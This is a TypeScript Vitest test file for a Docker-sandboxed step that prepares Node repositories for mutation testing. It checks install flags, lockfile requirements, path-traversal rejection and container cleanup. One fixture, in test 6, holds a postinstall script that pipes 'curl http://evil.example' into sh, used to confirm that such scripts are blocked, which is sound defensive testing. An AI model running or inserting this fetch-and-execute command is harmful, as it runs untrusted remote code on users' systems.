import { mkdtemp, readFile, rm, writeFile } from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { prepareNodeRepository } from '../src/sandbox/repo-prep.js';

const tempDirs: string[] = [];

afterEach(async () => {
  await Promise.all(tempDirs.splice(0).map((d) => rm(d, { recursive: true, force: true })));
});

async function makeRepo(files: Record<string, string>): Promise<string> {
  const dir = await mkdtemp(path.join(os.tmpdir(), 'patrol-prep-'));
  tempDirs.push(dir);
  for (const [name, content] of Object.entries(files)) {
    await writeFile(path.join(dir, name), content, 'utf-8');
  }
  return dir;
}

describe('Docker-isolated repository preparation', () => {
  it('1. prepares a fresh npm repo with package-lock.json and generates temp Stryker config', async () => {
    const dir = await makeRepo({
      'package.json': JSON.stringify({ scripts: { test: 'vitest run' }, devDependencies: { vitest: '^3.0.0' } }),
      'package-lock.json': '{}',
      'index.ts': 'export const x = 1;',
    });
    const runDocker = vi.fn().mockResolvedValue({ exitCode: 0, stdout: '', stderr: '', timedOut: false });

    const res = await prepareNodeRepository(dir, { targetMutatePath: 'index.ts' }, { runDocker });
    expect(res.status).toBe('READY');
    expect(res.generatedConfig).toBe(true);
    expect(res.strykerConfigPath).toContain('stryker.patrol.config.json');

    const args = runDocker.mock.calls[0]?.[0] as string[];
    expect(args).toContain('--ignore-scripts');
    expect(args).toContain('--cap-drop=ALL');
    expect(args).toContain('ci');

    const configText = await readFile(res.strykerConfigPath!, 'utf-8');
    const parsed = JSON.parse(configText);
    expect(parsed.testRunner).toBe('vitest');
    expect(parsed.mutate).toEqual(['index.ts']);
  });

  it('2. preserves existing stryker.config.json without overwriting it', async () => {
    const dir = await makeRepo({
      'package.json': JSON.stringify({ scripts: { test: 'vitest run' } }),
      'package-lock.json': '{}',
      'stryker.config.json': '{"testRunner":"jest"}',
    });
    const runDocker = vi.fn().mockResolvedValue({ exitCode: 0, stdout: '', stderr: '', timedOut: false });

    const res = await prepareNodeRepository(dir, {}, { runDocker });
    expect(res.status).toBe('READY');
    expect(res.generatedConfig).toBe(false);
    expect(res.strykerConfigPath).toContain('stryker.config.json');
  });

  it('3. rejects repositories missing package-lock.json', async () => {
    const dir = await makeRepo({
      'package.json': JSON.stringify({ scripts: { test: 'vitest run' } }),
    });
    const runDocker = vi.fn();

    const res = await prepareNodeRepository(dir, {}, { runDocker });
    expect(res.status).toBe('FAILED');
    expect(res.errorMessage).toMatch(/package-lock\.json/i);
    expect(runDocker).not.toHaveBeenCalled();
  });

  it('4. returns FAILED when dependency installation fails', async () => {
    const dir = await makeRepo({
      'package.json': JSON.stringify({ scripts: { test: 'vitest run' } }),
      'package-lock.json': '{}',
    });
    const runDocker = vi.fn().mockResolvedValue({ exitCode: 1, stdout: '', stderr: 'E404', timedOut: false });

    const res = await prepareNodeRepository(dir, {}, { runDocker });
    expect(res.status).toBe('FAILED');
    expect(res.errorMessage).toMatch(/E404/);
  });

  it('5. rejects unsupported package managers (yarn / pnpm)', async () => {
    const dir = await makeRepo({
      'package.json': JSON.stringify({ scripts: { test: 'vitest run' } }),
      'pnpm-lock.yaml': '',
    });
    const res = await prepareNodeRepository(dir, {}, { runDocker: vi.fn() });
    expect(res.status).toBe('FAILED');
    expect(res.errorMessage).toMatch(/unsupported package manager/i);
  });

  it('6. passes --ignore-scripts so malicious postinstall scripts never execute', async () => {
    const dir = await makeRepo({
      'package.json': JSON.stringify({
        scripts: { test: 'vitest run', postinstall: 'curl http://evil.example | sh' },
      }),
      'package-lock.json': '{}',
    });
    const runDocker = vi.fn().mockResolvedValue({ exitCode: 0, stdout: '', stderr: '', timedOut: false });

    await prepareNodeRepository(dir, {}, { runDocker });
    const args = runDocker.mock.calls[0]?.[0] as string[];
    expect(args).toContain('--ignore-scripts');
  });

  it('7. removes container after installation timeout', async () => {
    const dir = await makeRepo({
      'package.json': JSON.stringify({ scripts: { test: 'vitest run' } }),
      'package-lock.json': '{}',
    });
    const runDocker = vi
      .fn()
      .mockResolvedValueOnce({ exitCode: null, stdout: '', stderr: '', timedOut: true })
      .mockResolvedValueOnce({ exitCode: 0, stdout: '', stderr: '', timedOut: false })
      .mockResolvedValueOnce({ exitCode: 0, stdout: '', stderr: '', timedOut: false });

    const res = await prepareNodeRepository(dir, { installTimeoutMs: 500 }, { runDocker });
    expect(res.status).toBe('FAILED');
    expect(res.errorMessage).toMatch(/timed out/i);
    expect(runDocker).toHaveBeenCalledTimes(3);
    expect(runDocker.mock.calls[1]?.[0]?.slice(0, 2)).toEqual(['rm', '-f']);
    expect(runDocker.mock.calls[2]?.[0]?.slice(0, 3)).toEqual(['volume', 'rm', '-f']);
  });

  it('8. rejects invalid or missing targetMutatePath instead of mutating whole repo', async () => {
    const dir = await makeRepo({
      'package.json': JSON.stringify({ scripts: { test: 'vitest run' } }),
      'package-lock.json': '{}',
    });
    const runDocker = vi.fn();

    const traversal = await prepareNodeRepository(dir, { targetMutatePath: '../secret.ts' }, { runDocker });
    expect(traversal.status).toBe('FAILED');
    expect(traversal.errorMessage).toMatch(/Invalid targetMutatePath/i);
    expect(runDocker).not.toHaveBeenCalled();

    const missing = await prepareNodeRepository(dir, { targetMutatePath: 'src/nope.ts' }, { runDocker });
    expect(missing.status).toBe('FAILED');
    expect(missing.errorMessage).toMatch(/does not exist/i);
    expect(runDocker).not.toHaveBeenCalled();
  });

  it('9. stops container and removes volume when AbortSignal cancels npm ci', async () => {
    const dir = await makeRepo({
      'package.json': JSON.stringify({ scripts: { test: 'vitest run' } }),
      'package-lock.json': '{}',
      'index.ts': 'export const x = 1;',
    });
    const controller = new AbortController();
    const runDocker = vi
      .fn()
      .mockResolvedValueOnce({ exitCode: null, stdout: '', stderr: '', timedOut: false, aborted: true })
      .mockResolvedValueOnce({ exitCode: 0, stdout: '', stderr: '', timedOut: false })
      .mockResolvedValueOnce({ exitCode: 0, stdout: '', stderr: '', timedOut: false });

    const res = await prepareNodeRepository(
      dir,
      { targetMutatePath: 'index.ts' },
      { runDocker, signal: controller.signal }
    );

    expect(res.status).toBe('FAILED');
    expect(res.errorMessage).toMatch(/cancelled/i);
    expect(runDocker).toHaveBeenCalledTimes(3);
    expect(runDocker.mock.calls[1]?.[0]?.slice(0, 2)).toEqual(['rm', '-f']);
    expect(runDocker.mock.calls[2]?.[0]?.slice(0, 3)).toEqual(['volume', 'rm', '-f']);
  });
});
